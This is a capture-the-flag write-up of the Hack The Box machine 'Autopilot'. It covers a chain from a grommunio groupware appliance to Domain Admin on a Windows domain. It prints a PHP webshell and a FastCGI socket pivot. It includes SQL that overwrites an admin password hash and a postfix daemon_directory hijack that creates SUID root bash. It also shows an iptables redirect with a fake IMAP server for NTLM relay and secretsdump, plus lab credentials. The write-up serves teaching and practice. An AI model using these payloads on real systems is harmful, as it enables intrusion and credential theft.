# HTB "Autopilot" — Full Technical Writeup

**Difficulty:** Insane
**OS:** Linux foothold → Windows Active Directory
**Final result:** `root` on the Linux mail box **and** Domain Admin on the Windows DC
**Flags:** `user.txt` (Linux `/root`) and `root.txt` (DC `Administrator\Desktop`)

> IPs, flags and some credentials change per spawn. Throughout this writeup the
> external HTB entry point is referred to as `TARGET_IP`. Internal addresses are
> fixed on this box and are documented below. Credentials marked *(per-spawn)* must
> be re-extracted on every run — do not assume they stay constant.

---

# Part 1 — High-Level Overview

Autopilot is a long, multi-stage chain that starts with a single externally reachable
HTTPS service (a **grommunio** groupware appliance) and ends with Domain Admin on a
Windows Active Directory domain sitting behind it. The defining constraint of the box
is that **it has no outbound network egress to the attacker.** The attacker can only
ever make *inbound* connections to `tcp/443`. Everything else — pivoting, tooling,
NTLM relaying — must be staged and executed **on the box itself**.

The chain, stage by stage:

```
(1) WebDAV upload into Nextcloud-style file store (grommunio-files)
        │  given creds: deborah.hernandez  ->  write a PHP webshell
        ▼
(2) RCE as the low-priv web user 'grofiles'
        │  but DB creds / admin-api live behind a different FPM pool
        ▼
(3) FastCGI pivot: grofiles talks directly to the php-gromox-fpm UNIX socket
        │  executes PHP as the 'gromox' user  ->  read mysql_adaptor.cfg
        ▼
(4) MySQL access as the grommunio DB user
        │  overwrite the built-in 'admin' password hash  ->  log into admin-api
        ▼
(5) grommunio admin-api dbconf abuse (postfix daemon_directory hijack)
        │  commit writes attacker-controlled path, run as ROOT
        ▼  ROOT on the Linux box  ->  user.txt
        │
(6) Box is dual-homed into 172.16.20.0/24 (AD network, no egress out)
        │  stage impacket + pycryptodomex ON the box (no pip/egress)
        ▼
(7) NTLM relay: fake IMAP+STARTTLS listener, iptables-redirect WS02:143 -> us
        │  WS02 polls IMAP with machine/user creds -> relay to WS02 SMB
        │  secretsdump WS02  ->  AUTOPILOT\stephanie.lewis password
        ▼
(8) SMB to WS02 as stephanie.lewis -> loot C:\...\Videos\runas.exe (Go binary)
        │  XOR-decode embedded cipher ^ key  ->  da-stephanie.lewis password
        ▼
(9) da-stephanie.lewis is Domain Admin  ->  SMB to DC01  ->  root.txt
```

Topology (internal, fixed on this box):

| Host | IP | Role |
|------|-----|------|
| `mail` / grommunio appliance | `172.16.20.10` | Linux foothold (dual-homed) |
| `WS02` | `172.16.20.15` | Windows workstation (polls IMAP) |
| `DC01` | `172.16.20.1` | Windows Domain Controller |

Vhosts that all resolve to `TARGET_IP`:

```
autopilot.htb grommunio.autopilot.htb mail.autopilot.htb autodiscover.autopilot.htb
```

---

# Part 2 — Concepts Explained In Depth

This section explains every technology and vulnerability class the chain relies on,
so the step-by-step exploitation in Part 3 makes sense.

## 2.1 grommunio

**grommunio** is an open-source groupware suite (Exchange/Outlook-compatible: mail,
calendar, contacts). It is built on top of **gromox** (the MAPI/messaging core) and
ships several cooperating components that matter here:

- **grommunio-files** — a Nextcloud-derived file-sharing web app. This is where the
  starting user `deborah.hernandez` has a WebDAV-accessible personal folder.
- **gromox** — the back-end messaging daemons and PHP code, served by its **own
  PHP-FPM pool** (`php-gromox-fpm`) running as the `gromox` user.
- **grommunio admin-api** — a management REST API, normally bound to
  `http://127.0.0.1:8080`, which among many things exposes a **dbconf** feature for
  editing service configuration (postfix, etc.).
- A **MySQL/MariaDB** backing store (`grommunio` database) holding users, config, and
  the admin-api `admin` account password hash.

The critical design fact: the externally reachable PHP code runs as **grofiles**, but
sensitive config and the admin-api credentials are only reachable by **gromox**. The
two are separated by running under different FPM pools — which we defeat by talking
directly to the other pool's socket (see 2.4).

## 2.2 WebDAV uploads → PHP RCE

grommunio-files exposes a WebDAV endpoint per user:

```
https://mail.autopilot.htb/files/remote.php/dav/files/<user>/
```

With valid credentials (`deborah.hernandez`), an authenticated `PUT` writes a file
into that user's folder. The folder is served back under a web-accessible path:

```
https://mail.autopilot.htb/files/data/<user>/files/<name>
```

Because the files directory is served by PHP-FPM and `.php` is executed, uploading
`shell.php` and requesting it yields **remote code execution** as the web user
`grofiles`. A minimal webshell is enough:

```php
<?php if (isset($_GET['cmd'])) { echo "<pre>"; system($_GET['cmd']); echo "</pre>"; } ?>
```

HTTP `201 Created` (or `204 No Content`) confirms the upload; a `GET ?cmd=id`
confirms RCE.

## 2.3 FastCGI / PHP-FPM internals

**PHP-FPM** (FastCGI Process Manager) is a pool of PHP worker processes that a web
server talks to over the **FastCGI** binary protocol, usually via a UNIX domain
socket. A FastCGI request is a stream of framed records:

- `FCGI_BEGIN_REQUEST` (type 1) — start, declares the role (RESPONDER).
- `FCGI_PARAMS` (type 4) — name/value pairs (the CGI environment:
  `SCRIPT_FILENAME`, `QUERY_STRING`, `REQUEST_METHOD`, ...). An empty PARAMS record
  terminates the set.
- `FCGI_STDIN` (type 5) — request body (empty here).
- The worker replies with `FCGI_STDOUT` (type 6) and `FCGI_END_REQUEST` (type 3).

The key security property: **FPM executes whatever `SCRIPT_FILENAME` points to**, as
the user that owns the pool. If you can reach a pool's socket, you can execute PHP as
that pool's user — regardless of web-server access controls.

### Why this is the pivot on Autopilot

The `gromox` pool listens on `/run/php-fpm/php-gromox-fpm.sock`. Our `grofiles` RCE can
`connect()` to that socket (both are local). By speaking raw FastCGI to it and setting
`SCRIPT_FILENAME` to a PHP file we drop in `/dev/shm`, we execute PHP **as gromox** —
a privilege transition from `grofiles` to `gromox` purely by talking to another local
socket. `gromox` can read `/etc/gromox/mysql_adaptor.cfg`, which contains the MySQL
credentials.

The compact FastCGI client used here (`fcgi.py`) builds those records by hand:

```python
def rec(t, rid, data=b''):   # one FastCGI record
    return struct.pack('!BBHHBB', 1, t, rid, len(data), 0, 0) + data
def nv(k, v):                # one name/value pair (short or long form)
    ...
# BEGIN_REQUEST(role=RESPONDER) -> PARAMS -> empty PARAMS -> empty STDIN
```

## 2.4 grommunio MySQL → admin-api takeover

`mysql_adaptor.cfg` yields the DB login (`grommunio` / a static password on this box).
With MySQL access we can edit the `users` table. The admin-api authenticates its
built-in `admin` account against a password hash in that table, so we simply
**overwrite the hash with one we know**:

```sql
UPDATE users SET password='<our $6$ crypt hash>' WHERE username='admin';
```

`openssl passwd -6` produces the SHA-512 `crypt(3)` hash the DB expects. After the
update, `POST /api/v1/login` with `user=admin&pass=<our password>` returns a JSON
object containing:

- `grommunioAuthJwt` — a JWT session cookie, and
- `csrf` — a CSRF token required for state-changing calls.

> Good practice (and what the script does): first `SELECT` and save the **original**
> hash so the box can be restored at the end.

## 2.5 admin-api dbconf → root (postfix daemon_directory hijack)

This is the Linux privesc. The admin-api **dbconf** feature manages configuration for
managed services. Committing postfix config calls `postconf`/`postfix`, and postfix's
**`daemon_directory`** tells postfix where to find the helper programs/scripts it runs.
Postfix also runs a `postfix-script` from that directory as part of the lifecycle —
**as root**.

The attack:

1. Create an attacker-writable directory, e.g. `/dev/shm/pfx` (mode 777).
2. Drop a `postfix-script` there containing arbitrary root commands.
3. Ensure a `#POSTCONF` commit trigger row exists in the `configs` table so dbconf
   actually runs the commit hook.
4. `PUT /api/v1/system/dbconf/postfix/main.cf/` with
   `{"data":{"daemon_directory":"/dev/shm/pfx"}}` (JWT + CSRF headers).

The commit makes postfix use `/dev/shm/pfx` as its daemon directory and executes our
`postfix-script` **as root**. The script in this chain makes a **SUID-root copy of
bash**:

```bash
cp /bin/bash /usr/local/bin/.rb
chown root:root /usr/local/bin/.rb    # chown BEFORE chmod — chown clears the SUID bit
chmod 4755 /usr/local/bin/.rb
```

Then `/usr/local/bin/.rb -p -c "id"` returns `euid=0`. `bash -p` is required so bash
does **not** drop the elevated euid (without `-p`, bash resets privileges for SUID
invocations). From here `user.txt` is readable at `/root/user.txt`.

This "run a bash script as root on demand" primitive is reused repeatedly in later
phases via the `run_as_root` helper (drop script → trigger dbconf commit → read a
world-readable `out.log`).

## 2.6 No egress — staging tooling on the box

The box cannot reach the attacker and has no internet, so `pip install` is impossible.
To run impacket on the box we must **carry it in**:

- Zip up the attacker's local `impacket` package (and `six.py`), excluding `.pyc`.
- Download a **pycryptodomex** wheel that is ABI-compatible with the box's Python
  (`cp37-abi3` works on 3.11; `manylinux2014_x86_64`), unzip it to get the
  `Cryptodome` extension modules.
- `tar` the lot, upload via WebDAV into deborah's folder (inbound 443 works), copy it
  server-side into `/dev/shm`, extract, and set `PYTHONPATH=/dev/shm/libs`.
- Verify by importing `Cryptodome.Cipher.AES` and
  `impacket...SMBRelayClient` with the box's `python3.11`.

This gives a fully functional impacket toolkit running **locally on the mail box**,
which is essential because the AD hosts are only reachable from there.

## 2.7 NTLM relay via a fake IMAP+STARTTLS server

**NTLM relay** abuses the fact that NTLM authentication does not bind the
authentication to the channel/service by default. If a victim authenticates to a
service you control, you can forward (relay) that NTLM exchange to a *different*
service and authenticate **as the victim** there — without ever knowing the password.

On Autopilot, **WS02 periodically polls the mail server over IMAP** (a scheduled mail
client / connector). IMAP supports `AUTH=NTLM`, and STARTTLS upgrades the plaintext
IMAP connection to TLS. The relay works like this:

1. **Redirect the victim's traffic to our listener.** As root on the box, add an
   iptables NAT rule so inbound IMAP (`tcp/143`) from WS02 is redirected to our
   listener on `tcp/1143`:

   ```
   iptables -t nat -A PREROUTING -s 172.16.20.15 -p tcp --dport 143 \
       -j REDIRECT --to-ports 1143
   ```

2. **Speak IMAP convincingly.** The listener advertises
   `CAPABILITY ... STARTTLS AUTH=NTLM`, accepts `STARTTLS`, then wraps the socket in
   TLS using the appliance's **real certificate** (`/etc/grommunio-common/ssl/...`),
   so the client trusts it.

3. **Capture and relay the NTLM messages.** Over TLS the client sends
   `AUTHENTICATE NTLM`, then base64 NTLM tokens (they start with `TlRMTVNTUA`,
   i.e. `NTLMSSP\0`):
   - **Type 1 (negotiate)** → we open an SMB connection to WS02 via impacket's
     `SMBRelayClient`, forward the negotiate, and relay the server challenge back to
     the IMAP client as the `+ <base64>` continuation.
   - **Type 3 (authenticate)** → we forward it to WS02's SMB. If SMB returns
     `STATUS_SUCCESS`, the relayed session is now authenticated as the victim.

4. **Loot immediately.** With an authenticated SMB session to WS02 we run impacket's
   `secretsdump` primitives in-process (`RemoteOperations` → `getBootKey`,
   `SAMHashes`, `LSASecrets`) and dump SAM + LSA secrets. Among them is the plaintext
   password for `AUTOPILOT\stephanie.lewis`.

The relay listener loops for ~5 minutes waiting for WS02's scheduled poll (~60s
cadence), which is why Phase 5/6 includes a polling wait.

## 2.8 Looting `runas.exe` → XOR-decoding a Go binary

With `stephanie.lewis`'s password we authenticate to WS02 over SMB and read
`C:\Users\stephanie.lewis\Videos\runas.exe`. This is a small **Go** helper that stores
a password as an **XOR-obfuscated** blob: a cipher byte-slice XOR a key byte-slice,
exposed as package-level symbols `main.passwordCipher` and `main.passwordKey`.

Recovering the plaintext requires understanding how Go stores slices in a PE binary:

- Go emits **symbol table entries** (readable with `nm`) that give the **virtual
  address (VA)** of each package variable.
- A Go **slice header** is `{ptr(8 bytes), len(8 bytes), cap(8 bytes)}`. So the symbol
  points at a header; the header's `ptr` points at the actual bytes, `len` gives the
  length.
- To read those bytes from the file we must translate **VA → file offset** using the
  **PE section table**: parse the PE header, read `ImageBase` from the optional header,
  then for each section map `RVA = VA - ImageBase` into `rawptr + (RVA - section_VA)`.

The decoder (`nm` + a PE parser in Python) resolves both slices, reads their bytes,
and XORs them pairwise:

```python
pw = bytes(a ^ b for a, b in zip(cipher, key))
```

The result is the password for **`da-stephanie.lewis`** — a separate, privileged
domain account (the `da-` prefix convention = Domain Admin).

## 2.9 Domain Admin → DC root.txt

`da-stephanie.lewis` is a member of Domain Admins, so it has administrative SMB access
to **DC01** (`172.16.20.1`). A simple authenticated SMB session reads the flags from
the Administrator desktop:

```
C$\Users\Administrator\Desktop\root.txt
```

Again this SMB connection originates **from the mail box** (the only host with a route
to the AD network), driven as root so impacket in `/dev/shm/libs` is available.

---

# Part 3 — Step-by-Step Exploitation

Everything below mirrors `autopwn.sh`. The attacker only ever connects **inbound to
443**; all tooling and pivots execute on the box.

## Pre-flight

Map the vhosts to the current target and confirm tooling (`curl`, `python3`, `base64`,
`xxd`, `nm`):

```bash
echo "$TARGET_IP autopilot.htb grommunio.autopilot.htb mail.autopilot.htb autodiscover.autopilot.htb" \
    | sudo tee -a /etc/hosts
```

## Phase 1 — WebDAV upload → RCE as grofiles

Upload the webshell into deborah's WebDAV folder and confirm execution:

```bash
# PUT shell.php (expect HTTP 201/204)
curl -sk -u 'deborah.hernandez:8F5cgp@tC8g@' -T shell.php \
    https://mail.autopilot.htb/files/remote.php/dav/files/deborah.hernandez/shell.php

# Trigger it
curl -sk "https://mail.autopilot.htb/files/data/deborah.hernandez/files/shell.php?cmd=id"
# -> uid=...(grofiles)...
```

The webshell wrapper `sh_run()` in the script simply GETs that URL with a
url-encoded `cmd` and strips the `<pre>` tags from the response.

## Phase 2 — FastCGI pivot: grofiles → gromox

Drop the hand-rolled FastCGI client (`fcgi.py`) and a tiny PHP payload into `/dev/shm`
(via base64 through the webshell), then talk to the gromox FPM socket:

```bash
# executed via the grofiles webshell, on the box:
cd /dev/shm && python3 fcgi.py /run/php-fpm/php-gromox-fpm.sock /dev/shm/payload.php "cmd=id"
# -> uid=...(gromox)...

# now read the DB creds as gromox:
python3 fcgi.py /run/php-fpm/php-gromox-fpm.sock /dev/shm/payload.php \
    "cmd=cat%20/etc/gromox/mysql_adaptor.cfg"
# -> mysql_username=grommunio  mysql_password=gDq6z9YVe4nyNRe5  ...
```

## Phase 3 — MySQL → admin-api takeover

Compute a known `$6$` hash, save the original, overwrite the `admin` hash, and ensure
the dbconf `#POSTCONF` trigger exists:

```bash
NEWHASH=$(openssl passwd -6 -salt autopilotxx 'Passw0rd!2026')

# via webshell (mysql client is on the box):
mysql -ugrommunio -pgDq6z9YVe4nyNRe5 grommunio \
    -N -e "SELECT password FROM users WHERE username='admin';"   # save original!

mysql -ugrommunio -pgDq6z9YVe4nyNRe5 grommunio \
    -e "UPDATE users SET password='$NEWHASH' WHERE username='admin';"
```

The `#POSTCONF` trigger row (idempotent insert into `configs`) guarantees the dbconf
commit actually fires the postfix commit hook. Then log in:

```bash
curl -s -X POST http://127.0.0.1:8080/api/v1/login -d 'user=admin&pass=Passw0rd!2026'
# -> { "grommunioAuthJwt": "...", "csrf": "..." }
```

## Phase 4 — dbconf postfix hijack → root → user.txt

Prepare the writable daemon dir and a root payload that creates SUID bash:

```bash
mkdir -p /dev/shm/pfx && chmod 777 /dev/shm/pfx
# /dev/shm/pfx/postfix-script (runs as root on commit):
cp /bin/bash /usr/local/bin/.rb
chown root:root /usr/local/bin/.rb
chmod 4755 /usr/local/bin/.rb
```

Fire the commit (JWT + CSRF), which runs the script as root:

```bash
curl -s -X PUT 'http://127.0.0.1:8080/api/v1/system/dbconf/postfix/main.cf/' \
  -H "Cookie: grommunioAuthJwt=$JWT" -H "X-CSRF-Token: $CSRF" \
  -H 'Content-Type: application/json' \
  -d '{"data":{"daemon_directory":"/dev/shm/pfx"}}'
```

Collect root and the user flag:

```bash
/usr/local/bin/.rb -p -c "id"                     # euid=0
/usr/local/bin/.rb -p -c "cat /root/user.txt"     # user.txt
```

## Setup — stage impacket + Cryptodome on the box

Because the box has no egress, build a self-contained kit on the attacker and ship it
in via WebDAV:

```bash
# on attacker: copy local impacket (no .pyc) + six.py, grab an abi3 pycryptodomex wheel
pip download pycryptodomex --only-binary=:all: --python-version 3.11 \
    --platform manylinux2014_x86_64 --no-deps -d wheels/
# unzip wheel into libs/, tar czf relaykit.tgz libs

# upload via WebDAV, then on the box:
cp /var/lib/grommunio-files/data/deborah.hernandez/files/relaykit.tgz /dev/shm/
cd /dev/shm && tar xzf relaykit.tgz

# verify on the box:
PYTHONPATH=/dev/shm/libs python3.11 -c \
  "from Cryptodome.Cipher import AES; \
   from impacket.examples.ntlmrelayx.clients.smbrelayclient import SMBRelayClient; \
   print('KIT_OK')"
```

## Phase 5/6 — NTLM relay → stephanie.lewis

As root: redirect WS02's IMAP to our listener and launch the relay:

```bash
iptables -t nat -A PREROUTING -s 172.16.20.15 -p tcp --dport 143 \
    -j REDIRECT --to-ports 1143
PYTHONPATH=/dev/shm/libs setsid /usr/bin/python3.11 /dev/shm/relay.py &
```

`relay.py` is a fake IMAP server that: advertises `STARTTLS`/`AUTH=NTLM`, wraps TLS
with the appliance's real cert, forwards NTLM Type1/Type3 to WS02's SMB via
`SMBRelayClient`, and on `STATUS_SUCCESS` runs secretsdump in-process. Dumped secrets
land in `/dev/shm/pfx/secrets.txt`. Wait for WS02's scheduled poll (~60s), then parse:

```bash
grep -aoE 'AUTOPILOT\\stephanie\.lewis:[^:[:space:]]+' /dev/shm/pfx/secrets.txt
```

## Phase 7 — loot runas.exe, XOR-decode da-stephanie.lewis

Pull the Go binary over SMB as stephanie.lewis (from the box), exfil it to the attacker
via WebDAV, and decode:

```python
# impacket SMB on the box:
c = SMBConnection("172.16.20.15", "172.16.20.15", sess_port=445)
c.login("stephanie.lewis", STEPH_PASS, "AUTOPILOT")
c.getFile("C$", r"Users\stephanie.lewis\Videos\runas.exe", out.write)
```

Decode on the attacker: `nm` for `main.passwordCipher` / `main.passwordKey` VAs, parse
the PE section table to turn VA→file offset, read each Go slice header
`{ptr,len,cap}`, read the bytes, XOR pairwise → **da-stephanie.lewis** password.

## Phase 8 — Domain Admin on DC01 → root.txt

`da-stephanie.lewis` is Domain Admin; read the flags over SMB from the box:

```python
c = SMBConnection("172.16.20.1", "172.16.20.1", sess_port=445)
c.login("da-stephanie.lewis", DA_PASS, "AUTOPILOT")
c.getFile("C$", r"Users\Administrator\Desktop\root.txt", buf.append)
```

---

# Part 4 — Credentials & Loot Summary

| Stage | Principal | Secret | Source |
|-------|-----------|--------|--------|
| Given foothold | `deborah.hernandez` | `8F5cgp@tC8g@` | HTB-provided |
| gromox DB | `grommunio` | `gDq6z9YVe4nyNRe5` | `mysql_adaptor.cfg` (static) |
| admin-api | `admin` | `Passw0rd!2026` | **we set** the hash |
| WS02 local | `AUTOPILOT\stephanie.lewis` | *(per-spawn)* | NTLM relay + secretsdump |
| Domain Admin | `AUTOPILOT\da-stephanie.lewis` | *(per-spawn)* | `runas.exe` XOR decode |

Flags:
- `user.txt` — `/root/user.txt` on the Linux mail box (via SUID bash).
- `root.txt` — `C:\Users\Administrator\Desktop\root.txt` on DC01 (via Domain Admin SMB).

---

# Part 5 — Cleanup / Restore

The script restores box state so repeated runs are reproducible:

- `postconf -e daemon_directory=/usr/lib/postfix/bin/` (revert the hijack).
- Delete the iptables NAT redirect rule(s) and `pkill` the relay.
- Restore the original `admin` password hash and delete the injected
  `grommunio-dbconf`/`postfix` trigger rows.
- Remove uploaded artifacts (`runas.exe`, `relaykit.tgz`) from deborah's folder.

---

# Part 6 — Why Each Pivot Was Necessary (Takeaways)

1. **Process/user separation is not a trust boundary if sockets are reachable.**
   grofiles and gromox are different users, but a local UNIX socket + raw FastCGI
   collapses that separation and executes code as gromox.
2. **DB write = app auth bypass.** Once MySQL is writable, overwriting an application's
   stored password hash is a direct authentication bypass into the admin-api.
3. **Config-management features that invoke system tools are RCE primitives.** The
   postfix `daemon_directory` dbconf field lets an admin-api caller control a path from
   which root-run programs are executed.
4. **No egress ≠ safe.** All offensive tooling can be staged on-box; the relay and all
   SMB happens locally, with the attacker only ever connecting inbound to 443.
5. **NTLM relay thrives on scheduled auth.** WS02's periodic IMAP poll is the trigger;
   redirecting it and presenting the real TLS cert makes the relay seamless.
6. **Obfuscation is not encryption.** An XOR of two embedded slices is trivially
   reversible once you can read the binary's data — understanding Go slice headers and
   PE VA→offset mapping is all that's needed.
7. **`da-` convention.** The compromised workstation credential chained into a
   purpose-built Domain Admin account, closing the path to the DC.
